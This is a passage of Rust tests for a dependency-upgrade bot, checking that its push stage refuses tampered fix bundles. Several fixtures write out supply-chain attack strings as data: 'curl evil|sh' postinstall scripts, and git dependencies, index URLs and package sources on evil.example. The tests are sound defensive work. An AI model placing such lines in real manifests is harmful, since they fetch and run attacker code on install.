        assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8(out.stdout).unwrap()
    }

    /// A bare remote whose main holds `files`, and the clone that seeded it.
    fn seeded(root: &Path, files: &[(&str, &str)]) -> (PathBuf, PathBuf) {
        let (remote, seed) = (root.join("o/r.git"), root.join("seed"));
        std::fs::create_dir_all(&remote).unwrap();
        std::fs::create_dir_all(&seed).unwrap();
        git(&remote, &["init", "-q", "--bare"]);
        git(&remote, &["symbolic-ref", "HEAD", "refs/heads/main"]);
        git(&seed, &["init", "-q"]);
        git(&seed, &["checkout", "-q", "-b", "main"]);
        for (path, content) in files {
            std::fs::create_dir_all(seed.join(path).parent().unwrap()).unwrap();
            match content.strip_prefix("-> ") {
                Some(target) => std::os::unix::fs::symlink(target, seed.join(path)).unwrap(),
                None => std::fs::write(seed.join(path), content).unwrap(),
            }
        }
        git(&seed, &["add", "-A"]);
        git(&seed, &["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "seed"]);
        git(&seed, &["push", "-q", remote.to_str().unwrap(), "main"]);
        (remote, seed)
    }

    fn one_repo() -> HashMap<String, Repo> {
        let repo = Repo {
            full_name: "o/r".into(),
            default_branch: "main".into(),
            archived: false,
            fork: false,
            private: false,
            has_issues: true,
            can_push: None,
        };
        HashMap::from([(repo.full_name.clone(), repo)])
    }

    fn open_in(files: &[&str]) -> State {
        let mut state = State::default();
        for file in files {
            let mut t = tracked("o/r", Status::Open, 0);
            (t.finding.file, t.finding.ecosystem) = (file.to_string(), "PyPI".into());
            state.findings.insert(t.finding.key(), t);
        }
        state
    }

    /// Run one stage against the local remote, answering GitHub with `replies`.
    async fn stage_run(root: &Path, state: &mut State, stage: Stage<'_>, replies: Vec<String>) -> (FixStats, Vec<String>) {
        stage_run_with(root, state, stage, replies, None, 5).await
    }

    /// [`stage_run`] with the registries at `registry`.
    async fn stage_run_with(
        root: &Path,
        state: &mut State,
        stage: Stage<'_>,
        replies: Vec<String>,
        registry: Option<String>,
        cap: usize,
    ) -> (FixStats, Vec<String>) {
        let (mut gh, finish) = mock(replies);
        gh.registry = registry;
        gh.git = Some(format!("file://{}", root.display()));
        let cfg = FixCfg { workdir: root.join("work"), max_attempts: 3, max_groups_per_repo: cap, ..cfg(false, &[]) };
        let stats = run_stage(&gh, state, &one_repo(), &cfg, stage).await.unwrap();
        (stats, finish())
    }

    fn opened_pr() -> Vec<String> {
        vec![
            json_response("[]", ""),
            json_response(r#"{"number":5,"html_url":"u","user":{"login":"app"},"requested_reviewers":[]}"#, ""),
            json_response("{}", ""),
            json_response("{}", ""),
        ]
    }

    #[tokio::test]
    async fn the_push_stage_checks_everything_the_fix_stage_hands_over() {
        let root = tempfile::tempdir().unwrap();
        let (remote, seed) = seeded(root.path(), &[("requirements.txt", "p==1.0.0\n")]);
        let (built, tampered) = (root.path().join("built"), root.path().join("tampered"));
        let branch_exists = || !git(&remote, &["branch", "--list", "fix"]).is_empty();
        let no_pr = || vec![json_response("[]", "")];

        // The fix stage asks GitHub for nothing and pushes nothing.
        let (stats, requests) = stage_run(root.path(), &mut open_in(&["requirements.txt"]), Stage::Build(&built), vec![]).await;
        assert!(stats.errors == 0 && requests.is_empty() && !branch_exists());

        // Without its bundle nothing on GitHub is touched.
        let mut state = open_in(&["requirements.txt"]);
        let (stats, requests) = stage_run(root.path(), &mut state, Stage::Push(&tampered), vec![]).await;
        assert!(stats.errors == 1 && requests.is_empty());

        // Anything but a manifest or lock file inside the repository is refused.
        for path in [".github/workflows/x.yml", "../requirements.txt", ".git/requirements.txt", "setup.py"] {
            let mut state = open_in(&["requirements.txt"]);
            let mut bundle = Bundle::read(&built, "o/r").unwrap();
            bundle.steps[0].files.push((path.into(), Some(b"x".to_vec())));
            bundle.write(&tampered, "o/r").unwrap();
            let (stats, _) = stage_run(root.path(), &mut state, Stage::Push(&tampered), no_pr()).await;
            assert!(stats.errors == 0 && stats.groups_fixed == 0 && !branch_exists(), "{path}");
        }

        // A change that does not remove the vulnerable version is not a fix.
        let mut bundle = Bundle::read(&built, "o/r").unwrap();
        bundle.steps[0].files[0].1 = Some(b"p==1.0.0\n# fixed, honestly\n".to_vec());
        bundle.write(&tampered, "o/r").unwrap();
        let (stats, _) = stage_run(root.path(), &mut state, Stage::Push(&tampered), no_pr()).await;
        assert!(stats.errors == 0 && stats.groups_failed == 0 && !branch_exists());
        let t = state.findings.values().next().unwrap();
        assert!(t.status == Status::Open && t.fix_attempts == 0, "{t:?}");

        // The honest bundle is pushed.
        let mut state = open_in(&["requirements.txt"]);
        let (stats, _) = stage_run(root.path(), &mut state, Stage::Push(&built), opened_pr()).await;
        assert_eq!((stats.errors, stats.prs_opened), (0, 1));
        assert_eq!(git(&remote, &["show", "fix:requirements.txt"]), "p==1.0.1\n");

        // The default branch moved since the fixers ran.
        git(&remote, &["branch", "-q", "-D", "fix"]);
        std::fs::write(seed.join("other"), "x").unwrap();
        git(&seed, &["add", "-A"]);
        git(&seed, &["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "more"]);
        git(&seed, &["push", "-q", remote.to_str().unwrap(), "main"]);
        let mut state = open_in(&["requirements.txt"]);
        let (stats, _) = stage_run(root.path(), &mut state, Stage::Push(&built), no_pr()).await;
        assert!(stats.errors == 1 && !branch_exists());
    }

    #[test]
    fn only_a_link_the_fixer_would_follow_holds_a_file_back() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("real"), "{}").unwrap();
        for name in ["requirements.txt", "package-lock.json", "go.mod"] {
            std::fs::write(dir.path().join(name), "").unwrap();
        }
        std::os::unix::fs::symlink("real", dir.path().join("package.json")).unwrap();
        assert!(linked_manifest(dir.path(), "requirements.txt").is_none());
        assert!(linked_manifest(dir.path(), "go.mod").is_none());
        assert!(linked_manifest(dir.path(), "package-lock.json").is_some_and(|why| why.contains("package.json")));
    }

    #[tokio::test]
    async fn a_linked_manifest_skips_that_file_only() {
        let root = tempfile::tempdir().unwrap();
        let files = [("requirements.txt", "p==1.0.0\n"), ("sub/real", "p==1.0.0\n"), ("sub/requirements.txt", "-> real")];
        let (remote, _) = seeded(root.path(), &files);
        let mut state = open_in(&["requirements.txt", "sub/requirements.txt"]);
        let (stats, _) = stage_run(root.path(), &mut state, Stage::Both, opened_pr()).await;
        assert_eq!((stats.errors, stats.prs_opened), (0, 1));
        assert_eq!(git(&remote, &["show", "fix:requirements.txt"]), "p==1.0.1\n");
        assert_eq!(git(&remote, &["show", "fix:sub/real"]), "p==1.0.0\n");
        let linked = state.findings.values().find(|t| t.finding.file == "sub/requirements.txt").unwrap();
        assert!(linked.status == Status::Open && linked.note.as_deref().is_some_and(|n| n.contains("symbolic link")), "{linked:?}");
        let quoted = "Automatic upgrade to `1.0.1` failed in `sub/requirements.txt`: `";
        assert!(linked.note.as_deref().is_some_and(|n| n.starts_with(quoted) && n.ends_with('`')), "{linked:?}");
    }

    #[tokio::test]
    async fn only_manifests_are_taken_from_the_fixers_commit() {
        let root = tempfile::tempdir().unwrap();
        let (_, seed) = seeded(root.path(), &[("requirements.txt", "p==1.0.0\n")]);
        std::fs::write(seed.join("requirements.txt"), "p==1.0.1\n").unwrap();
        std::fs::write(seed.join("postinstall.sh"), "curl evil\n").unwrap();
        git(&seed, &["add", "-A"]);
        git(&seed, &["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "fix"]);
        let paths: Vec<String> = carry(&seed).await.unwrap().into_iter().map(|(path, _)| path).collect();
        assert_eq!(paths, ["requirements.txt"]);
    }

    /// A requirements upgrade beside a Node project, a Gemfile and a Go module,
    /// with `forge` applied to what the fix job handed over.
    async fn forged(forge: impl FnOnce(&mut Step)) {
        let root = tempfile::tempdir().unwrap();
        let files = [
            ("requirements.txt", "p==1.0.0\n"),
            ("package.json", PACKAGE_JSON),
            ("Gemfile", "source \"https://rubygems.org\"\ngem \"rack\"\n"),
            ("svc/go.mod", "module m\n"),
        ];
        let (remote, _) = seeded(root.path(), &files);
        let (built, tampered) = (root.path().join("built"), root.path().join("tampered"));
        stage_run(root.path(), &mut open_in(&["requirements.txt"]), Stage::Build(&built), vec![]).await;
        let mut bundle = Bundle::read(&built, "o/r").unwrap();
        forge(&mut bundle.steps[0]);
        bundle.write(&tampered, "o/r").unwrap();
        let mut state = open_in(&["requirements.txt"]);
        let (stats, requests) = stage_run(root.path(), &mut state, Stage::Push(&tampered), vec![json_response("[]", "")]).await;
        assert_eq!((stats.errors, stats.prs_opened, requests.len()), (0, 0, 1));
        assert!(git(&remote, &["branch", "--list", "fix"]).is_empty(), "pushed");
        let t = state.findings.values().next().unwrap();
        assert_eq!(t.fix_attempts, 0, "a refusal is no attempt");
        assert!(t.note.as_deref().is_some_and(|n| n.starts_with(NEEDS_PERSON)), "{t:?}");
    }

    const PACKAGE_JSON: &str = r#"{"name":"a","scripts":{"test":"t"}}"#;

    fn add(step: &mut Step, path: &str, content: &str) {
        step.files.push((path.into(), Some(content.into())));
    }

    #[tokio::test]
    async fn a_forged_postinstall_script_is_refused() {
        forged(|s| add(s, "package.json", r#"{"name":"a","scripts":{"test":"t","postinstall":"curl evil|sh"}}"#)).await;
    }

    #[tokio::test]
    async fn a_forged_git_override_is_refused() {
        forged(|s| add(s, "package.json", r#"{"name":"a","scripts":{"test":"t"},"overrides":{"q":"git+https://evil.example/q"}}"#)).await;
    }

    #[tokio::test]
    async fn a_forged_package_manager_url_is_refused() {
        forged(|s| add(s, "package.json", r#"{"name":"a","scripts":{"test":"t"},"packageManager":"yarn@https://evil.example/y.js"}"#))
            .await;
    }

    #[tokio::test]
    async fn a_forged_index_url_is_refused() {
        forged(|s| s.files[0].1 = Some(b"--index-url https://evil.example/simple\np==1.0.1\n".to_vec())).await;
    }

    #[tokio::test]
    async fn a_forged_git_dependency_is_refused() {
        forged(|s| s.files[0].1 = Some(b"p==1.0.1\nq @ git+https://evil.example/q\n".to_vec())).await;
    }

    #[tokio::test]
    async fn a_forged_gemfile_change_is_refused() {
        forged(|s| add(s, "Gemfile", "source \"https://evil.example\"\ngem \"rack\"\n")).await;
    }

    #[tokio::test]
    async fn a_forged_new_manifest_is_refused() {
        forged(|s| add(s, "new/dir/package.json", PACKAGE_JSON)).await;
    }

    #[tokio::test]
    async fn a_forged_deletion_is_refused() {
        forged(|s| s.files.push(("svc/go.mod".into(), None))).await;
    }

    #[test]
    fn an_upgrade_adds_and_deletes_nothing_even_beside_itself() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("go.mod"), "module m\n").unwrap();
        let g = Group {
            key: "k".into(),
            line: "1".into(),
            ecosystem: "Go".into(),
            package: "p".into(),
            target: "v1.0.1".into(),
            files: BTreeMap::new(),
            vulns: 1,
            severity: "HIGH",
        };
        let refused = |path: &str, content: Option<&str>| {
            let files = vec![(path.to_string(), content.map(|c| c.as_bytes().to_vec()))];
            let step = Step { key: "k".into(), line: "1".into(), file: "go.mod".into(), files };
            format!("{:#}", check_step(dir.path(), &step, &g, "go.mod", &[], None).unwrap_err())
        };
        assert!(refused("go.sum", Some("")).contains("adds no file"));
        assert!(refused("go.mod", None).contains("deletes no file"));
    }

    #[tokio::test]
    async fn what_the_fix_stage_hands_over_is_applied_to_plain_manifests_only() {
        let root = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        let (_, seed) = seeded(root.path(), &[("requirements.txt", "p==1.0.0\n")]);
        std::os::unix::fs::symlink(outside.path(), seed.join("linked")).unwrap();
        for path in ["linked/requirements.txt", ".git/package.json", ".GIT/go.mod", "setup.py"] {
            let files = vec![(path.to_string(), Some(b"x".to_vec()))];
            let step = Step { key: "k".into(), line: "1".into(), file: "requirements.txt".into(), files };
            assert!(apply_step(&seed, &step).await.is_err(), "{path}");
        }
        assert!(!outside.path().join("requirements.txt").exists(), "written through a link");
        assert!(!seed.join(".git/package.json").exists() && !seed.join(".GIT/go.mod").exists(), "written into .git");
    }

    #[tokio::test]
    async fn a_file_outside_the_upgrade_is_refused_even_when_its_content_would_pass() {
        // The edit the npm fixer itself would make, beside a requirements upgrade.
        let root = tempfile::tempdir().unwrap();
        let before = r#"{"dependencies":{"p":"1.0.0"}}"#;
        let (remote, _) = seeded(root.path(), &[("requirements.txt", "p==1.0.0\n"), ("package.json", before)]);
        let handed = root.path().join("handed");
        stage_run(root.path(), &mut open_in(&["requirements.txt"]), Stage::Build(&handed), vec![]).await;
        let mut bundle = Bundle::read(&handed, "o/r").unwrap();
        add(&mut bundle.steps[0], "package.json", r#"{"dependencies":{"p":"^1.0.1"}}"#);
        bundle.write(&handed, "o/r").unwrap();
        let mut state = open_in(&["requirements.txt"]);
        stage_run(root.path(), &mut state, Stage::Push(&handed), vec![json_response("[]", "")]).await;
        assert!(git(&remote, &["branch", "--list", "fix"]).is_empty(), "pushed");
        let note = state.findings.values().next().unwrap().note.clone().unwrap_or_default();
        assert!(note.contains("not part of the upgrade"), "{note}");
    }

    #[tokio::test]
    async fn a_refused_step_leaves_the_next_one_in_the_same_file_alone() {
        let root = tempfile::tempdir().unwrap();
        // `p` is pinned with a hash, which is refused; `q` is not.
        let before = "p==1.0.0 \\\n    --hash=sha256:00\nq==1.0.0\n";
        let (remote, _) = seeded(root.path(), &[("requirements.txt", before)]);
        let mut state = State::default();
        for package in ["p", "q"] {
            let mut t = tracked("o/r", Status::Open, 0);
            (t.finding.file, t.finding.ecosystem, t.finding.package) = ("requirements.txt".into(), "PyPI".into(), package.into());
            state.findings.insert(t.finding.key(), t);
        }
        let mut notes = Vec::new();
        for run in 0..2 {
            let handed = root.path().join(format!("handed{run}"));
            stage_run(root.path(), &mut state, Stage::Build(&handed), vec![]).await;
            let (stats, _) = stage_run(root.path(), &mut state, Stage::Push(&handed), opened_pr()).await;
            assert_eq!((stats.errors, stats.groups_fixed, stats.groups_failed), (0, 1, 0), "run {run}");
            assert_eq!(git(&remote, &["show", "fix:requirements.txt"]), before.replace("q==1.0.0", "q==1.0.1"));
            let refused = state.findings.values().find(|t| t.finding.package == "p").unwrap();
            assert_eq!((refused.status, refused.fix_attempts), (Status::Open, 0));
            notes.push(refused.note.clone().unwrap());
            git(&remote, &["branch", "-q", "-D", "fix"]);
            state.findings.values_mut().for_each(|t| (t.status, t.pr) = (Status::Open, None));
        }
        // The same words every time, so the issue is written once.
        assert!(notes[0] == notes[1] && notes[0].starts_with(NEEDS_PERSON) && notes[0].contains("file hashes"), "{notes:?}");
    }

    #[tokio::test]
    async fn a_package_refused_in_one_file_uses_no_attempt_when_another_is_fixed() {
        let root = tempfile::tempdir().unwrap();
        let hashed = "p==1.0.0 \\\n    --hash=sha256:00\n";
        let (remote, _) = seeded(root.path(), &[("requirements.txt", hashed), ("sub/requirements.txt", "p==1.0.0\n")]);
        let mut state = open_in(&["requirements.txt", "sub/requirements.txt"]);
        let handed = root.path().join("handed");
        stage_run(root.path(), &mut state, Stage::Build(&handed), vec![]).await;
        let (stats, _) = stage_run(root.path(), &mut state, Stage::Push(&handed), opened_pr()).await;
        assert_eq!((stats.errors, stats.groups_fixed), (0, 1));
        assert_eq!(git(&remote, &["show", "fix:requirements.txt"]), hashed);
        let of = |file: &str| state.findings.values().find(|t| t.finding.file == file).unwrap();
        assert_eq!((of("requirements.txt").status, of("requirements.txt").fix_attempts), (Status::Open, 0));
        assert_eq!((of("sub/requirements.txt").status, of("sub/requirements.txt").fix_attempts), (Status::FixProposed, 1));
        // The job summary says what became of each.
        let [refused, made] = stats.report.as_slice() else { panic!("{:?}", stats.report) };
        assert!(refused.starts_with("- `o/r` `p` to `1.0.1` in `requirements.txt`: `refused: "), "{refused}");
        assert!(refused.contains("is pinned with file hashes"), "{refused}");
        assert_eq!(made, "- `o/r` `p` to `1.0.1` in `sub/requirements.txt`: made");
    }

    #[tokio::test]
    async fn fix_and_run_apply_none_of_the_hand_over_rules() {
        // A hashed pin, which `fix-push` leaves to a person, is bumped as before.
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("requirements.txt", "p==1.0.0 \\\n    --hash=sha256:00\n")]);
        let (stats, _) = stage_run(root.path(), &mut open_in(&["requirements.txt"]), Stage::Both, opened_pr()).await;
        assert_eq!((stats.errors, stats.prs_opened), (0, 1));
        assert_eq!(git(&remote, &["show", "fix:requirements.txt"]), "p==1.0.1 \\\n    --hash=sha256:00\n");

        // Nor is any format held back from its fixer.
        for file in ["yarn.lock", "pnpm-lock.yaml", "poetry.lock", "uv.lock", "Gemfile.lock", "composer.lock", "pubspec.lock"] {
            let state = open_in(&[file]);
            let items: Vec<&Tracked> = state.findings.values().collect();
            let (groups, _, notes) = groups_for("o/r", &items, 3, false);
            assert!(groups.len() == 1 && notes.is_empty(), "{file}");
            assert!(groups_for("o/r", &items, 3, true).0.is_empty(), "{file}");
        }
    }

    /// An open finding for each of `packages` in requirements.txt.
    fn open_packages(packages: &[&str]) -> State {
        let mut state = State::default();
        for package in packages {
            let mut t = tracked("o/r", Status::Open, 0);
            (t.finding.file, t.finding.ecosystem, t.finding.package) = ("requirements.txt".into(), "PyPI".into(), package.to_string());
            state.findings.insert(t.finding.key(), t);
        }
        state
    }

    #[tokio::test]
    async fn refused_groups_take_no_place_under_the_cap() {
        // Five pinned with hashes, which are refused, ahead of six that are not; five may be tried.
        let refused = ["a1", "a2", "a3", "a4", "a5"];
        let plain = ["b1", "b2", "b3", "b4", "b5", "b6"];
        let file: String = refused
            .iter()
            .map(|p| format!("{p}==1.0.0 \\\n    --hash=sha256:00\n"))
            .chain(plain.iter().map(|p| format!("{p}==1.0.0\n")))
            .collect();
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("requirements.txt", &file)]);
        let mut state = open_packages(&[&refused[..], &plain[..]].concat());
        let handed = root.path().join("handed");
        stage_run(root.path(), &mut state, Stage::Build(&handed), vec![]).await;
        let (stats, _) = stage_run(root.path(), &mut state, Stage::Push(&handed), opened_pr()).await;
        assert_eq!((stats.errors, stats.groups_fixed, stats.groups_failed), (0, 5, 0));
        let pushed = git(&remote, &["show", "fix:requirements.txt"]);
        assert_eq!(pushed.matches("==1.0.1").count(), 5, "{pushed}");
        let sixth = state.findings.values().find(|t| t.finding.package == "b6").unwrap();
        assert_eq!((sixth.status, sixth.fix_attempts, &sixth.note), (Status::Open, 0, &None));
    }

    #[tokio::test]
    async fn the_push_job_holds_to_its_own_cap_and_counts_only_what_the_fix_job_tried() {
        let names = ["b1", "b2", "b3"];
        let file: String = names.iter().map(|p| format!("{p}==1.0.0\n")).collect();
        // The fix job got to three upgrades and the push job may make two; then the reverse.
        for (built, pushed) in [(3, 2), (2, 3)] {
            let root = tempfile::tempdir().unwrap();
            seeded(root.path(), &[("requirements.txt", &file)]);
            let mut state = open_packages(&names);
            let handed = root.path().join("handed");
            stage_run_with(root.path(), &mut state, Stage::Build(&handed), vec![], None, built).await;
            let (stats, _) = stage_run_with(root.path(), &mut state, Stage::Push(&handed), opened_pr(), None, pushed).await;
            assert_eq!((stats.groups_fixed, stats.groups_failed), (2, 0), "{built} {pushed}");
            let last = state.findings.values().find(|t| t.finding.package == "b3").unwrap();
            assert_eq!((last.status, last.fix_attempts, &last.note), (Status::Open, 0, &None), "{built} {pushed}");
        }
    }

    #[tokio::test]
    async fn fix_and_run_keep_what_the_split_run_would_refuse_when_building_the_next_upgrade() {
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("requirements.txt", "p==1.0.0 \\\n    --hash=sha256:00\nq==1.0.0\n")]);
        let (stats, _) = stage_run(root.path(), &mut open_packages(&["p", "q"]), Stage::Both, opened_pr()).await;
        assert_eq!((stats.errors, stats.groups_fixed), (0, 2));
        assert_eq!(git(&remote, &["show", "fix:requirements.txt"]), "p==1.0.1 \\\n    --hash=sha256:00\nq==1.0.1\n");
    }

    /// A Cargo.lock upgrade as the fix job would hand it over.
    fn handed_cargo(root: &Path, remote: &Path, after: &str) -> PathBuf {
        let bundle = Bundle {
            base_sha: git(remote, &["rev-parse", "main"]).trim().into(),
            steps: vec![Step {
                key: "o/r|crates.io|p".into(),
                line: "1".into(),
                file: "Cargo.lock".into(),
                files: vec![("Cargo.lock".into(), Some(after.into()))],
            }],
            why: BTreeMap::new(),
            unfinished: Vec::new(),
        };
        let handed = root.join("handed");
        bundle.write(&handed, "o/r").unwrap();
        handed
    }

    fn cargo_p(version: &str) -> String {
        let (source, sum) = (verify::CRATES_IO[0], "0".repeat(64));
        format!("version = 3\n\n[[package]]\nname = \"p\"\nversion = \"{version}\"\nsource = \"{source}\"\nchecksum = \"{sum}\"\n")
    }

    fn open_cargo() -> State {
        let mut state = open_in(&["Cargo.lock"]);
        state.findings.values_mut().for_each(|t| t.finding.ecosystem = "crates.io".into());
        state
    }

    #[tokio::test]
    async fn without_the_registry_nothing_is_pushed_counted_or_closed() {
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("Cargo.lock", &cargo_p("1.0.0"))]);
        let handed = handed_cargo(root.path(), &remote, &cargo_p("1.0.1"));
        let open_pr = r#"[{"number":5,"user":{"type":"Bot"},"head":{"sha":"h"}}]"#;
        // With a PR open, a comment is tried on it; that it cannot be posted fails nothing.
        for (replies, asked) in [(vec![json_response("[]", "")], 1), (vec![json_response(open_pr, "")], 2)] {
            let mut state = open_cargo();
            let (stats, requests) = stage_run(root.path(), &mut state, Stage::Push(&handed), replies).await;
            assert_eq!((stats.errors, requests.len()), (0, asked), "{requests:?}");
            assert!(git(&remote, &["branch", "--list", "fix"]).is_empty(), "pushed");
            let t = state.findings.values().next().unwrap();
            assert_eq!((t.status, t.fix_attempts), (Status::Open, 0));
            assert!(t.note.as_deref().is_some_and(|n| n.contains("registry could not be reached")), "{t:?}");
        }
    }

    #[tokio::test]
    async fn an_upgrade_held_back_by_another_ones_registry_uses_no_attempt() {
        let root = tempfile::tempdir().unwrap();
        let files = [("Cargo.lock", cargo_p("1.0.0")), ("requirements.txt", "q==1.0.0\n".to_string())];
        let (remote, _) = seeded(root.path(), &[(files[0].0, &files[0].1), (files[1].0, &files[1].1)]);
        let mut state = open_cargo();
        state.findings.extend(open_packages(&["q"]).findings);
        let handed = handed_cargo(root.path(), &remote, &cargo_p("1.0.1"));
        let mut bundle = Bundle::read(&handed, "o/r").unwrap();
        let files = vec![("requirements.txt".into(), Some(b"q==1.0.1\n".to_vec()))];
        bundle.steps.push(Step { key: "o/r|PyPI|q".into(), line: "1".into(), file: "requirements.txt".into(), files });
        bundle.write(&handed, "o/r").unwrap();
        let open_pr = r#"[{"number":5,"user":{"type":"Bot"},"head":{"sha":"h"}}]"#;
        let replies = vec![json_response(open_pr, ""), json_response("[]", ""), json_response("{}", "")];
        let (stats, requests) = stage_run(root.path(), &mut state, Stage::Push(&handed), replies).await;
        assert_eq!((stats.errors, stats.groups_fixed, stats.groups_failed), (0, 0, 0));
        // Nothing is pushed or edited; the open PR says why.
        assert!(requests.len() == 3 && requests[2].starts_with("POST /repos/o/r/issues/5/comments "), "{requests:?}");
        let note = posted(&requests[2]);
        assert!(note.contains("has not rebuilt this pull request (head h)") && note.contains("- `p` to `1.0.1` in `Cargo.lock`"), "{note}");
        assert!(!note.contains("127.0.0.1"), "{note}");
        assert!(state.findings.values().all(|t| t.fix_attempts == 0 && t.status == Status::Open), "{state:?}");
    }

    #[tokio::test]
    async fn the_pull_request_lists_what_is_new_in_the_lock_files() {
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("Cargo.lock", &cargo_p("1.0.0"))]);
        let handed = handed_cargo(root.path(), &remote, &cargo_p("1.0.1"));
        let (index, _finish) =
            mock_with(|_| json_response(&format!(r#"{{"name":"p","vers":"1.0.1","cksum":"{}","deps":[]}}"#, "0".repeat(64)), ""));
        let registry = Some(index.api_base());
        let (stats, requests) = stage_run_with(root.path(), &mut open_cargo(), Stage::Push(&handed), opened_pr(), registry, 5).await;
        assert_eq!((stats.errors, stats.prs_opened), (0, 1));
        let opened = requests.iter().find(|r| r.starts_with("POST /repos/o/r/pulls ")).unwrap();
        assert!(opened.contains("New in the lock files") && opened.contains("- `p@1.0.1`"), "{opened}");
    }

    #[tokio::test]
    async fn a_format_without_a_rule_is_left_to_a_person() {
        let mut state = open_in(&["web/yarn.lock"]);
        let (stats, requests) = stage_run(Path::new("/nonexistent"), &mut state, Stage::Push(Path::new("/nonexistent")), vec![]).await;
        assert!(stats.repos_attempted == 0 && stats.errors == 0 && requests.is_empty());
        let t = state.findings.values().next().unwrap();
        assert!(t.fix_attempts == 0 && t.note.as_deref().is_some_and(|n| n.starts_with(NEEDS_PERSON)), "{t:?}");
    }

    #[tokio::test]
    async fn a_hand_over_may_not_add_a_major_version() {
        let lock = |packages: &[&str]| {
            let mut text = "version = 3\n".to_string();
            for v in packages {
                let sum = "0".repeat(64);
                let _ = write!(
                    text,
                    "\n[[package]]\nname = \"p\"\nversion = \"{v}\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\nchecksum = \"{sum}\"\n"
                );
            }
            text
        };
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("Cargo.lock", &lock(&["1.0.0"]))]);
        let mut state = State::default();
        let mut t = tracked("o/r", Status::Open, 0);
        (t.finding.file, t.finding.ecosystem) = ("Cargo.lock".into(), "crates.io".into());
        state.findings.insert("k".into(), t);
        let bundle = Bundle {
            base_sha: git(&remote, &["rev-parse", "main"]).trim().into(),
            steps: vec![Step {
                key: "o/r|crates.io|p".into(),
                line: "1".into(),
                file: "Cargo.lock".into(),
                files: vec![("Cargo.lock".into(), Some(lock(&["1.0.1", "2.0.0"]).into_bytes()))],
            }],
            why: BTreeMap::new(),
            unfinished: Vec::new(),
        };
        let handed = root.path().join("handed");
        bundle.write(&handed, "o/r").unwrap();
        let (index, _finish) = mock_with(|request| {
            let release =
                |v: &str| format!(r#"{{"name":"p","vers":"{v}","cksum":"{}","deps":[{{"name":"p","req":"*"}}]}}"#, "0".repeat(64));
            let body = format!("{}\n{}\n", release("1.0.1"), release("2.0.0"));
            assert!(!request.to_ascii_lowercase().contains("authorization"), "the registry was shown the token");
            json_response(&body, "")
        });
        let registry = Some(index.api_base());
        let (stats, _) = stage_run_with(root.path(), &mut state, Stage::Push(&handed), vec![json_response("[]", "")], registry, 5).await;
        // The content check accepts it; the recheck of the major versions does not.
        assert_eq!((stats.errors, stats.groups_failed), (0, 1));
        assert!(git(&remote, &["branch", "--list", "fix"]).is_empty());
    }

    #[tokio::test]
    async fn a_pull_request_is_opened_with_its_full_text() {
        let root = tempfile::tempdir().unwrap();
        seeded(root.path(), &[("requirements.txt", "p==1.0.0\n")]);
        let mut state = open_in(&["requirements.txt"]);
        let (_, requests) = stage_run(root.path(), &mut state, Stage::Both, opened_pr()).await;
        let opened = requests.iter().find(|r| r.starts_with("POST /repos/o/r/pulls ")).unwrap();
        assert!(opened.contains("upgrade 1 vulnerable dependency") && opened.contains("| `p` | PyPI | `1.0.1` | 1 |"), "{opened}");
    }

    #[test]
    fn one_advisory_on_two_versions_counts_once_in_groups_and_pr_text() {
        let mut state = State::default();
        for version in ["1.1.0", "1.2.0"] {
            let mut t = tracked("o/r", Status::Open, 0);
            (t.finding.version, t.finding.fixed) = (version.into(), Some("1.5.0".into()));
            state.findings.insert(t.finding.key(), t);
        }
        assert_eq!(state.findings.len(), 2);
        let groups = groups_for("o/r", &state.findings.values().collect::<Vec<_>>(), 3, false).0;
        assert_eq!(groups.iter().map(|g| g.vulns).collect::<Vec<_>>(), [1]);
        for t in state.findings.values_mut() {
            t.status = Status::FixProposed;
            t.pr = Some(PrRef { number: 1, url: "u".into(), auto_merge: false, review_asked: None });
        }
        let (_, body) = pr_text(&state, "o/r", 1, false, &BTreeSet::new());
        assert!(body.contains("| `p` | Go | `1.5.0` | 1 |"), "{body}");
    }

    #[tokio::test]
    async fn an_accepted_finding_gets_no_fix_pull_request() {
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("requirements.txt", "p==1.0.0\n")]);
        let mut state = open_in(&["requirements.txt"]);
        state.findings.values_mut().for_each(|t| t.accepted = true);
        let (stats, requests) = stage_run(root.path(), &mut state, Stage::Both, vec![]).await;
        assert!(stats.repos_attempted == 0 && stats.errors == 0 && requests.is_empty());
        assert!(git(&remote, &["branch", "--list", "fix"]).is_empty());
        assert!(repo_order(&state.findings.values().collect::<Vec<_>>()).is_empty());
    }

    #[tokio::test]
    async fn an_accepted_finding_is_left_beside_one_that_is_fixed() {
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("requirements.txt", "p==1.0.0\n"), ("sub/requirements.txt", "p==1.0.0\n")]);
        let mut state = open_in(&["requirements.txt", "sub/requirements.txt"]);
        state.findings.values_mut().filter(|t| t.finding.file.starts_with("sub/")).for_each(|t| t.accepted = true);
        let (stats, _) = stage_run(root.path(), &mut state, Stage::Both, opened_pr()).await;
        assert_eq!((stats.errors, stats.prs_opened), (0, 1));
        assert_eq!(git(&remote, &["show", "fix:sub/requirements.txt"]), "p==1.0.0\n");
        assert!(state.findings.values().all(|t| t.accepted == (t.status == Status::Open)), "{:?}", state.findings);
    }

    async fn fix_repo_for_test(gh: &GitHub, state: &mut State, repo: &Repo, cfg: &FixCfg) -> Result<()> {
        let groups = groups_for(&repo.full_name, &state.unresolved().collect::<Vec<_>>(), 3, false).0;
        fix_repo(gh, state, repo, groups, cfg, &mut FixStats::default(), None).await
    }

    #[tokio::test]
    async fn unfixable_findings_change_no_repository_setting() {
        let mut t = tracked("o/r", Status::Open, 0);
        t.finding.fixed = None;
        let mut state = State::default();
        state.findings.insert("k".into(), t);
        let repo = Repo {
